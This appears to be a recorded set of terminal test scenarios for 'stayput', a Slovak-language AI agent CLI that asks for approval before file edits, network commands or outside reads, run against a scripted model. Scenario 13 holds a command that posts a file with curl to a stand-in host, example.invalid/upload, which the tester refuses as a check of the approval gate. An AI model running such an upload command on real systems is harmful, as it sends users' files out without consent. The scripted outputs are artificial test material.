## 01-help

```text
$ stayput --help
Stayput pracuje v aktuálnom priečinku. Kým z neho niečo odíde, opýta sa.
Použitie:
stayput "zhrň notes.md": urobí jednu úlohu
stayput: pýta si úlohy po jednej
stayput -: prečíta úlohu zo štandardného vstupu
Príkazy:
stayput approve [číslo]: rozhodnutie o úlohe, ktorá čaká na schválenie
stayput undo: vráti najnovšiu zmenu
stayput tasks: zoznam úloh
stayput stop: zastaví všetky bežiace úlohy
stayput models: zoznam modelov a uložených kľúčov
stayput doctor: skontroluje model, izoláciu, kľúče a denník
stayput journal verify: skontroluje záznam o tom, čo sa dialo
stayput help príkaz: pomoc k jednému príkazu
Voľby:
--model meno: local, anthropic alebo anthropic:id
--port číslo: port modelového servera v tomto počítači
--json: jeden objekt JSON na riadok
-q, --quiet: len schvaľovanie, chyby a výsledok
-v, --verbose: aj hotové kroky, priečinok a podrobnosti chýb
--plain: bez zvukového znamenia
--lang sk, cs alebo en: jazyk
-h, --help: táto pomoc
-V, --version: verzia

[exit 0, 0.13 s]

$ stayput -h
Stayput pracuje v aktuálnom priečinku. Kým z neho niečo odíde, opýta sa.
Použitie:
stayput "zhrň notes.md": urobí jednu úlohu
stayput: pýta si úlohy po jednej
stayput -: prečíta úlohu zo štandardného vstupu
Príkazy:
stayput approve [číslo]: rozhodnutie o úlohe, ktorá čaká na schválenie
stayput undo: vráti najnovšiu zmenu
stayput tasks: zoznam úloh
stayput stop: zastaví všetky bežiace úlohy
stayput models: zoznam modelov a uložených kľúčov
stayput doctor: skontroluje model, izoláciu, kľúče a denník
stayput journal verify: skontroluje záznam o tom, čo sa dialo
stayput help príkaz: pomoc k jednému príkazu
Voľby:
--model meno: local, anthropic alebo anthropic:id
--port číslo: port modelového servera v tomto počítači
--json: jeden objekt JSON na riadok
-q, --quiet: len schvaľovanie, chyby a výsledok
-v, --verbose: aj hotové kroky, priečinok a podrobnosti chýb
--plain: bez zvukového znamenia
--lang sk, cs alebo en: jazyk
-h, --help: táto pomoc
-V, --version: verzia

[exit 0, 0.1 s]

$ stayput models --help
stayput models: zoznam modelov a uložených kľúčov
--exam: vyskúša model a dá mu známku
--key anthropic: uloží kľúč; vypýta si ho a neukáže
--forget anthropic: odstráni uložený kľúč
Voľby:
--model meno: local, anthropic alebo anthropic:id
--port číslo: port modelového servera v tomto počítači
--json: jeden objekt JSON na riadok
-q, --quiet: len schvaľovanie, chyby a výsledok
-v, --verbose: aj hotové kroky, priečinok a podrobnosti chýb
--plain: bez zvukového znamenia
--lang sk, cs alebo en: jazyk
-h, --help: táto pomoc
-V, --version: verzia

[exit 0, 0.21 s]

$ stayput undo --help
stayput undo: vráti najnovšiu zmenu
--force: aj súbory, ktoré sa medzitým zmenili; najprv sa uložia
Voľby:
--model meno: local, anthropic alebo anthropic:id
--port číslo: port modelového servera v tomto počítači
--json: jeden objekt JSON na riadok
-q, --quiet: len schvaľovanie, chyby a výsledok
-v, --verbose: aj hotové kroky, priečinok a podrobnosti chýb
--plain: bez zvukového znamenia
--lang sk, cs alebo en: jazyk
-h, --help: táto pomoc
-V, --version: verzia

[exit 0, 0.18 s]

$ stayput approve --help
stayput approve [číslo]: rozhodnutie o úlohe, ktorá čaká na schválenie
Voľby:
--model meno: local, anthropic alebo anthropic:id
--port číslo: port modelového servera v tomto počítači
--json: jeden objekt JSON na riadok
-q, --quiet: len schvaľovanie, chyby a výsledok
-v, --verbose: aj hotové kroky, priečinok a podrobnosti chýb
--plain: bez zvukového znamenia
--lang sk, cs alebo en: jazyk
-h, --help: táto pomoc
-V, --version: verzia

[exit 0, 0.21 s]

$ stayput --version
stayput 0.1.0

[exit 0, 0.27 s]
```

## 02-usage-errors

```text
$ stayput --bogus
Chyba: Neznámy argument: --bogus
Pomoc zobrazí príkaz: stayput --help

[exit 64, 0.13 s]

$ stayput --model gpt x
Chyba: --model prijíma local, anthropic alebo anthropic:id
Pomoc zobrazí príkaz: stayput --help

[exit 64, 0.12 s]

$ stayput -q -v x
Chyba: Toto sa nedá použiť naraz: --quiet a --verbose
Pomoc zobrazí príkaz: stayput --help

[exit 64, 0.22 s]

$ stayput x tasks
Chyba: Zadajte úlohu alebo príkaz, nie oboje.

[exit 64, 0.16 s]

$ stayput ''
Chyba: Úloha je prázdna.

[exit 64, 0.29 s]

$ stayput --key invented-123
Kľúč sa nikdy nepíše do príkazového riadka. Použite: stayput models --key anthropic

[exit 64, 0.21 s]

$ stayput --lang de x
Chyba: --lang prijíma sk, cs alebo en
Pomoc zobrazí príkaz: stayput --help

[exit 64, 0.12 s]

$ stayput undoo
Chyba: undoo nie je príkaz. Mysleli ste: stayput undo
Ak chcete slovo poslať modelu ako úlohu, spustite: stayput -- undoo

[exit 64, 0.13 s]
```

## 03-first-start-no-model

```text
$ stayput 'do it'
Chyba: V tomto počítači nebeží žiadny model. Spustite llama-server a skúste to znova.

[exit 1, 0.18 s]

$ stayput
Napíšte úlohu a stlačte Enter. Prázdny riadok program ukončí. Úlohy na seba nenadväzujú.
>>> keys 'hello\n' at 0.1 s
hello
Chyba: V tomto počítači nebeží žiadny model. Spustite llama-server a skúste to znova.
Napíšte úlohu a stlačte Enter. Prázdny riadok program ukončí. Úlohy na seba nenadväzujú.
>>> keys '\n' at 0.2 s


[exit 1, 0.17 s]

$ stayput doctor
V tomto počítači nebeží žiadny model. Spustite llama-server a skúste to znova.
Izolácia: funguje. Príkazy bežia oddelene.
systémové úložisko kľúčov sa nedá použiť: neodpovedalo podľa očakávania
Denník: zatiaľ žiadny

[exit 1, 0.99 s]

$ stayput models
V tomto počítači nebeží žiadny model. Spustite llama-server a skúste to znova.
systémové úložisko kľúčov sa nedá použiť: neodpovedalo podľa očakávania

[exit 0, 0.13 s]
```

## 04-port-closed

```text
$ stayput --port 1 'do it'
Chyba: model nie je dostupný

[exit 1, 0.11 s]

$ stayput --model anthropic 'do it'
Chyba: systémové úložisko kľúčov sa nedá použiť: neodpovedalo podľa očakávania

[exit 1, 0.25 s]

$ stayput --model anthropic --port 1 'do it'
Chyba: Voľba --port platí len pre model v tomto počítači.

[exit 1, 0.19 s]
```

## 05-normal-task

```text
$ stayput 'do it'
Model: scripted
Čítanie súboru notes.md
odpoveď: It is a meeting.
odpoveď: The budget is 40 euro.
Hotovo.

[exit 0, 0.57 s]
```

## 06-long-answer

```text
$ stayput 'do it'
Model: scripted
odpoveď: The meeting was about the budget.
odpoveď: The budget is 40 euro, e.g. for food.
odpoveď: Three points follow:
odpoveď: 1. Book the room.
odpoveď: 2. Send the invitation.
odpoveď: 3. Bring 2.5 kg of coffee.
odpoveď: ` ` `
odpoveď: cp notes.md notes.bak
odpoveď: ` ` `

~~ 2.1 s with no output ~~
odpoveď: This part has no full stop and keeps going on and on This part has no
odpoveď: full stop and keeps going on and on This part has no full stop and
odpoveď: keeps going on and on This part has no full stop and keeps going on and
odpoveď: on This part has no full stop and keeps going on and on This part has
odpoveď: no full stop and keeps going on and on This part has no full stop and
odpoveď: keeps going on and on This part has no full stop and keeps going on and
odpoveď: on This part has no full stop and keeps going on and on This part has
odpoveď: no full stop and keeps going on and on This part has no full stop and
odpoveď: keeps going on and on This part has no full stop and keeps going on and
odpoveď: on This part has no full stop and keeps going on and on This part has
odpoveď: no full stop and keeps going on and on This part has no full stop and
odpoveď: keeps going on and on This part has no full stop and keeps going on and
odpoveď: on This part has no full stop and keeps
odpoveď: going on and on This part has no full stop and keeps going on and on
odpoveď: This part has no full stop and keeps going on and on This part has no
odpoveď: full stop and keeps going on and on This part has no full stop and
odpoveď: keeps going on and on This part has no full stop and keeps going on and
odpoveď: on This part has no full stop and keeps going on and on This part has
odpoveď: no full stop and keeps going on and on This part has no full stop and
odpoveď: keeps going on and on
odpoveď: That is all.
Hotovo.

[exit 0, 4.57 s]
```

## 07-bare-prompt

```text
$ stayput
Napíšte úlohu a stlačte Enter. Prázdny riadok program ukončí. Úlohy na seba nenadväzujú.
>>> keys 'sumarize\x7f\x7f\x7f\x7fmarize notes.md\n' at 0.1 s
sumarize<08> <08><08> <08><08> <08><08> <08>marize notes.md
Model: scripted
odpoveď: First.
Hotovo.
Napíšte úlohu a stlačte Enter. Prázdny riadok program ukončí. Úlohy na seba nenadväzujú.
>>> keys 'again\n' at 0.7 s
again
Model: scripted
odpoveď: Second.
Hotovo.
Napíšte úlohu a stlačte Enter. Prázdny riadok program ukončí. Úlohy na seba nenadväzujú.
>>> keys '\n' at 1.1 s


[exit 0, 1.09 s]
```

## 08-slow-model

```text
$ stayput 'do it'
Model: scripted

~~ 30.1 s with no output ~~
Stále pracujem.

~~ 30.0 s with no output ~~
Stále pracujem.

~~ 4.9 s with no output ~~
odpoveď: Here at last.
Hotovo.

[exit 0, 65.62 s]
```

## 09-slow-stream

```text
$ stayput 'do it'
Model: scripted

~~ 2.1 s with no output ~~
odpoveď: The answer starts and

~~ 2.0 s with no output ~~
odpoveď: then

~~ 3.0 s with no output ~~
odpoveď: pauses for a

~~ 2.0 s with no output ~~
odpoveď: while

~~ 30.0 s with no output ~~
Stále pracujem.
odpoveď: and ends here.
Hotovo.

[exit 0, 40.6 s]
```

## 10-approve-edit

```text
$ stayput 'do it'
Model: scripted
<07>Treba schválenie.
Stayput chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom stayput undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 0.9 s
áno
Schválené.
Úprava súboru .envrc, pridané riadky: 1, odstránené: 1
odpoveď: Done.
Hotovo.

[exit 0, 1.07 s]
```

## 11-approve-edit-multiline

```text
$ stayput 'do it'
Model: scripted
<07>Treba schválenie.
Stayput chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 6, odstránené: 1
Odstráni: export PORT=80
Pridá, riadok 1 z 6: export PORT=443
Pridá, riadok 2 z 6: export HOST=a.invalid
Pridá, riadok 3 z 6: prázdny riadok
Pridá, riadok 4 z 6: if true; then
Pridá, riadok 5 z 6: [8 medzier] echo ready
Pridá, riadok 6 z 6: fi
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom stayput undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'viac\n' at 0.9 s
viac
Súbor: WORK/.envrc
Odstráni: export PORT=80
Pridá, riadok 1 z 6: export PORT=443
Pridá, riadok 2 z 6: export HOST=a.invalid
Pridá, riadok 3 z 6: prázdny riadok
Pridá, riadok 4 z 6: if true; then
Pridá, riadok 5 z 6: [8 medzier] echo ready
Pridá, riadok 6 z 6: fi
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 1.3 s
áno
Schválené.
Úprava súboru .envrc, pridané riadky: 6, odstránené: 1
odpoveď: Done.
Hotovo.

[exit 0, 1.47 s]
```

## 12-approve-command

```text
$ stayput 'do it'
Model: scripted
<07>Treba schválenie.
Stayput chce spustiť príkaz.
Príkaz: curl -s https://example.invalid/status
Priečinok: WORK
Komu: example.invalid, port 443
Údaje na odoslanie: všetko, čo príkaz vie prečítať v tomto priečinku
Dôvod otázky: potrebuje sieť
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: nie
Napíšte spustiť, nie alebo viac. Potom stlačte Enter.
>>> keys 'spustiť\n' at 0.5 s
spustiť
Schválené.
Spustenie príkazu: curl -s https://example.invalid/status
Nepodarilo sa: Spustenie príkazu: curl -s https://example.invalid/status
odpoveď: Done.
Hotovo.

[exit 0, 2.32 s]
```

## 13-approve-long-command

```text
$ stayput 'do it'
Model: scripted
<07>Treba schválenie.
Stayput chce spustiť príkaz.
Príkaz: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-0 [... 375 znakov sa neukazuje ...] m-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Priečinok: WORK
Komu: example.invalid, port 443
Údaje na odoslanie: všetko, čo príkaz vie prečítať v tomto priečinku
Dôvod otázky: potrebuje sieť
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: nie
Vypísaná je len časť. Celý text vypíše slovo viac. Dovtedy sa to nedá schváliť.
Napíšte nie alebo viac. Potom stlačte Enter.
>>> keys 'spustiť\n' at 0.6 s
spustiť
Nepotvrdené. Najprv napíšte slovo viac.
Napíšte nie alebo viac. Potom stlačte Enter.
>>> keys 'viac\n' at 0.9 s
viac
Príkaz, riadok 1 z 2: printf %s item-000 item-001 item-002 item-003 item-004 item-005 item-006 item-007 item-008 item-009 item-010 item-011 item-012 item-013 item-014 item-015 item-016 item-017 item-018 item-019 item-020 item-021 item-022 item-023 item-024 item-025 item-026 item-027 item-028 item-029 item-030 item-031 item-032 item-033 item-034 item-035 item-036 item-037 item-038 item-039 item-040 item-041 item-042 item-043 item-044 item-045 item-046 item-047 item-048 item-049 item-050 item-051 item-052 item-053 item
Príkaz, riadok 2 z 2: -054 item-055 item-056 item-057 item-058 item-059 > list.txt && curl -s -d @list.txt https://example.invalid/upload
Priečinok: WORK
Komu: example.invalid, port 443
Napíšte spustiť, nie alebo viac. Potom stlačte Enter.
>>> keys 'nie\n' at 1.2 s
nie
Zamietnuté.
odpoveď: Done.
Koniec.

[exit 3, 1.38 s]
```

## 14-approve-outside-read

```text
$ stayput 'do it'
Model: scripted
<07>Treba schválenie.
Stayput chce čítať súbor mimo priečinka.
Súbor: TOP/other.txt
Údaje na odoslanie: žiadne
Dôvod otázky: súbor je mimo priečinka
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 0.9 s
áno
Schválené.
Čítanie súboru TOP/other.txt
odpoveď: Done.
Hotovo.

[exit 0, 1.02 s]
```

## 15-mistyped

```text
$ stayput 'do it'
Model: scripted
<07>Treba schválenie.
Stayput chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom stayput undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys '\n' at 0.9 s

Nepotvrdené.
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'yse\n' at 1.2 s
yse
Nepotvrdené.
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'y\n' at 1.5 s
y
Nepotvrdené.
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno.\n' at 1.8 s
áno.
Nepotvrdené.
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys '"áno"\n' at 2.2 s
"áno"
Nepotvrdené.
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'yes\n' at 2.5 s
yes
Nepotvrdené.
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys '  ÁNO  \n' at 2.8 s
  ÁNO  
Schválené.
Úprava súboru .envrc, pridané riadky: 1, odstránené: 1
odpoveď: Done.
Hotovo.

[exit 0, 3.04 s]
```

## 16-no-diacritics

```text
$ stayput 'do it'
Model: scripted
<07>Treba schválenie.
Stayput chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom stayput undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'ano\n' at 0.8 s
ano
Schválené.
Úprava súboru .envrc, pridané riadky: 1, odstránené: 1
odpoveď: Done.
Hotovo.

[exit 0, 1.05 s]
```

## 17-nfd-input

```text
$ stayput 'do it'
Model: scripted
<07>Treba schválenie.
Stayput chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom stayput undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 0.8 s
áno
Schválené.
Úprava súboru .envrc, pridané riadky: 1, odstránené: 1
odpoveď: Done.
Hotovo.
>>> keys "NEVER SEEN 'Potom stlačte Enter.'" at 1.0 s

[exit 0, 1.03 s]
```

## 18-verb-without-diacritics

```text
$ stayput 'do it'
Model: scripted
<07>Treba schválenie.
Stayput chce spustiť príkaz.
Príkaz: curl -s https://example.invalid/status
Priečinok: WORK
Komu: example.invalid, port 443
Údaje na odoslanie: všetko, čo príkaz vie prečítať v tomto priečinku
Dôvod otázky: potrebuje sieť
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: nie
Napíšte spustiť, nie alebo viac. Potom stlačte Enter.
>>> keys 'spustit\n' at 0.6 s
spustit
Schválené.
Spustenie príkazu: curl -s https://example.invalid/status
Nepodarilo sa: Spustenie príkazu: curl -s https://example.invalid/status
odpoveď: Done.
Hotovo.
>>> keys "NEVER SEEN 'Potom stlačte Enter.'" at 2.2 s

[exit 0, 2.25 s]
```

## 19-refuse

```text
$ stayput 'do it'
Model: scripted
<07>Treba schválenie.
Stayput chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom stayput undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'nie\n' at 0.7 s
nie
Zamietnuté.
odpoveď: I did not change anything.
Koniec.

[exit 3, 0.79 s]
```

## 20-ctrl-d-at-approval

```text
$ stayput 'do it'
Model: scripted
<07>Treba schválenie.
Stayput chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom stayput undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys '\x04' at 0.8 s
^D<08><08>Bez odpovede. Zamietnuté.
odpoveď: Done.
Koniec.

[exit 3, 0.94 s]
```

## 21-ctrl-c-approval

```text
$ stayput 'do it'
Model: scripted
<07>Treba schválenie.
Stayput chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom stayput undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys '\x03' at 0.7 s
^CBez odpovede. Zamietnuté.
Zastavené.

[exit 130, 0.82 s]
```

## 22-ctrl-c-bare-prompt

```text
$ stayput
Napíšte úlohu a stlačte Enter. Prázdny riadok program ukončí. Úlohy na seba nenadväzujú.
>>> keys '\x03' at 0.4 s
^C
[exit 130, 0.39 s]
```

## 23-ctrl-c-model-wait

```text
$ stayput 'do it'
Model: scripted
>>> keys '\x03' at 2.1 s
^CZastavené.

[exit 130, 2.17 s]
```

## 24-ctrl-c-streaming

```text
$ stayput 'do it'
Model: scripted
odpoveď: One sentence.
>>> keys '\x03' at 0.8 s
^Codpoveď: Half of the next
Zastavené.

[exit 130, 0.96 s]
```

## 25-ctrl-c-command

```text
$ stayput 'do it'
Model: scripted
Spustenie príkazu: sleep 20
>>> keys '\x03' at 3.0 s
^CNepodarilo sa: Spustenie príkazu: sleep 20
Zastavené.

[exit 130, 3.24 s]
```

## 26-pipe-and-approve-later

```text
$ stayput 'do it'  (no terminal)
[stderr] Model: scripted
[stderr] Treba schválenie.
Stayput chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom stayput undo
Nie je tu nikto, kto by odpovedal, preto sa nič neurobilo.
Rozhodnite v termináli príkazom: stayput approve 1a2c8e9d6da-5a79-0
Číslo môžete vynechať: stayput approve

[exit 2, 0.49 s]

$ stayput tasks
Úloha 1a2c8e9d6da-5a79-0: čaká na schválenie. Začiatok 2026-12-30 21:44 UTC. do it

[exit 0, 0.18 s]

$ stayput approve  (no terminal)
[stderr] Na schválenie treba terminál. Spustite v termináli: stayput approve

[exit 2, 0.17 s]

$ stayput approve 99999
Chyba: taká úloha neexistuje

[exit 1, 0.3 s]

$ stayput approve
Model: scripted
<07>Treba schválenie.
Stayput chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom stayput undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'nie\n' at 0.6 s
nie
Zamietnuté.
odpoveď: Done.
Koniec.

[exit 3, 0.71 s]

$ stayput approve
Chyba: Žiadna úloha nečaká na schválenie.

[exit 1, 0.3 s]
```

## 27-undo

```text
$ stayput undo
Chyba: nie je čo vrátiť

[exit 1, 0.22 s]

$ stayput 'do it'
Model: scripted
<07>Treba schválenie.
Stayput chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Údaje na odoslanie: žiadne
Dôvod otázky: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, príkazom stayput undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 0.2 s
áno
Schválené.
Úprava súboru .envrc, pridané riadky: 1, odstránené: 1
odpoveď: Changed.
Hotovo.

[exit 0, 0.43 s]

$ stayput undo
Obnovené: .envrc

[exit 0, 0.48 s]

$ stayput undo
Chyba: nie je čo vrátiť

[exit 1, 0.37 s]
```

## 28-undo-changed-since

```text
$ stayput 'do it'
Model: scripted
Úprava súboru notes.md, pridané riadky: 1, odstránené: 1
odpoveď: Changed.
Hotovo.

[exit 0, 0.48 s]

$ echo more >> notes.md

$ stayput undo
Chyba: tieto súbory sa medzitým zmenili, nič sa nevrátilo: notes.md
Ak chcete tieto súbory uložiť a aj tak obnoviť, spustite: stayput undo --force

[exit 1, 0.19 s]

$ stayput undo --force
Obnovené: notes.md

[exit 0, 0.68 s]
```

## 29-tasks-stop-journal

```text
$ stayput tasks
Nie sú žiadne úlohy.

[exit 0, 0.17 s]

$ stayput journal verify
Denník je prázdny.

[exit 0, 0.45 s]

$ stayput 'summarize notes.md'
Model: scripted
odpoveď: Short.
Hotovo.

[exit 0, 0.61 s]

$ stayput 'read the other file and tell me everything about it, please, in as much detail as you can manage today'  (no terminal)
[stderr] Model: scripted
[stderr] Treba schválenie.
Stayput chce čítať súbor mimo priečinka.
Súbor: TOP/other.txt
Údaje na odoslanie: žiadne
Dôvod otázky: súbor je mimo priečinka
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno
Nie je tu nikto, kto by odpovedal, preto sa nič neurobilo.
Rozhodnite v termináli príkazom: stayput approve 1a2c8e9dd44-5ac3-0
Číslo môžete vynechať: stayput approve

[exit 2, 0.52 s]

$ stayput tasks
Úloha 1a2c8e9dd44-5ac3-0: čaká na schválenie. Začiatok 2026-12-30 21:44 UTC. read the other file and tell me everything about it, please, in as much detail as you can manage tod...
Úloha 1a2c8e9db13-5aa8-0: hotová. Začiatok 2026-12-30 21:44 UTC. summarize notes.md

[exit 0, 0.18 s]

$ stayput stop
Zastavené úlohy: 0

[exit 0, 0.26 s]

$ stayput journal verify
Denník je v poriadku. Kontrolný odtlačok: 260eae0db2a1529aa6523d35980be1f4f13c59ffbfe7b9f3ff2d877e65684775

[exit 0, 0.23 s]

$ stayput journal verify --head 00
Chyba: chýba koniec denníka

[exit 1, 0.21 s]
```

## 30-doctor-models

```text
$ stayput doctor
Model v tomto počítači: scripted (llama-server)
Izolácia: funguje. Príkazy bežia oddelene.
systémové úložisko kľúčov sa nedá použiť: neodpovedalo podľa očakávania
Denník: zatiaľ žiadny

[exit 0, 1.13 s]

$ stayput models
Model v tomto počítači: scripted (llama-server)
Veľkosť kontextu v tokenoch: 8192
Skúška: model ju ešte neabsolvoval. Pracuje so známkou B.
systémové úložisko kľúčov sa nedá použiť: neodpovedalo podľa očakávania

[exit 0, 0.3 s]

$ stayput models --key openai
Chyba: Podporovaný je len poskytovateľ anthropic.

[exit 1, 0.11 s]

$ stayput models --forget openai
Chyba: Podporovaný je len poskytovateľ anthropic.

[exit 1, 0.12 s]

$ stayput models --key anthropic  (no terminal)
[stderr] Chyba: Na uloženie kľúča treba terminál. Nič sa neuložilo.

[exit 64, 0.1 s]
```

## 31-exam

```text
$ stayput models --exam
Skúška: hotový test 1 z 24.
Skúška: hotový test 2 z 24.
Skúška: hotový test 3 z 24.
Skúška: hotový test 4 z 24.
Skúška: hotový test 5 z 24.
Skúška: hotový test 6 z 24.
Skúška: hotový test 7 z 24.
Skúška: hotový test 8 z 24.
Skúška: hotový test 9 z 24.
Skúška: hotový test 10 z 24.
Skúška: hotový test 11 z 24.
Skúška: hotový test 12 z 24.
Skúška: hotový test 13 z 24.
Skúška: hotový test 14 z 24.
Skúška: hotový test 15 z 24.
Skúška: hotový test 16 z 24.
Skúška: hotový test 17 z 24.
Skúška: hotový test 18 z 24.
Skúška: hotový test 19 z 24.
Skúška: hotový test 20 z 24.
Skúška: hotový test 21 z 24.
Skúška: hotový test 22 z 24.
Skúška: hotový test 23 z 24.
Skúška: hotový test 24 z 24.
Známka zo skúšky C. Úspešné testy: 0 z 24.

[exit 0, 0.41 s]

$ stayput models
Model v tomto počítači: scripted (llama-server)
Veľkosť kontextu v tokenoch: 8192
Známka zo skúšky C. Úspešné testy: 0 z 24.
systémové úložisko kľúčov sa nedá použiť: neodpovedalo podľa očakávania

[exit 0, 0.6 s]
```

## 32-limit-steps

```text
$ stayput 'do it'
Model: scripted
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Poznámka: Využitých je 80 percent limitu: počet krokov.
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Hľadanie v tomto priečinku
Chyba: úloha dosiahla limit: počet krokov

[exit 1, 2.5 s]
```

## 33-repeating

```text
$ stayput 'do it'
Model: scripted
Čítanie súboru notes.md
Čítanie súboru notes.md
Chyba: model stále žiada to isté

[exit 1, 0.65 s]
```

## 34-loading

```text
$ stayput 'do it'
Model: scripted
Chyba: model sa ešte načítava. Skúste to o chvíľu.

[exit 1, 0.6 s]
```

## 35-busy-1s

```text
$ stayput 'do it'
Model: scripted
Chyba: priveľa požiadaviek. Skúste to o 1 sekundu.

[exit 1, 0.57 s]
```

## 36-busy-3s

```text
$ stayput 'do it'
Model: scripted
Chyba: priveľa požiadaviek. Skúste to o 3 sekundy.

[exit 1, 0.7 s]
```

## 37-busy-25s

```text
$ stayput 'do it'
Model: scripted
Chyba: priveľa požiadaviek. Skúste to o 25 sekúnd.

[exit 1, 0.65 s]
```

## 38-busy

```text
$ stayput 'do it'
Model: scripted
Chyba: priveľa požiadaviek. Skúste to neskôr.

[exit 1, 0.59 s]
```

## 39-unauthorized

```text
$ stayput 'do it'
Model: scripted
Chyba: kľúč chýba alebo nebol prijatý. Uložte ho príkazom: stayput models --key anthropic

[exit 1, 0.75 s]
```

## 40-server-error

```text
$ stayput 'do it'
Model: scripted
Chyba: modelový server odpovedal stavom 500

[exit 1, 0.63 s]
```

## 41-garbage

```text
$ stayput 'do it'
Model: scripted
Chyba: odpoveď modelového servera sa nedala prečítať

[exit 1, 0.52 s]
```

## 42-cut-off

```text
$ stayput 'do it'
Model: scripted
odpoveď: Half a sent
Chyba: odpoveď sa prerušila

[exit 1, 0.59 s]
```

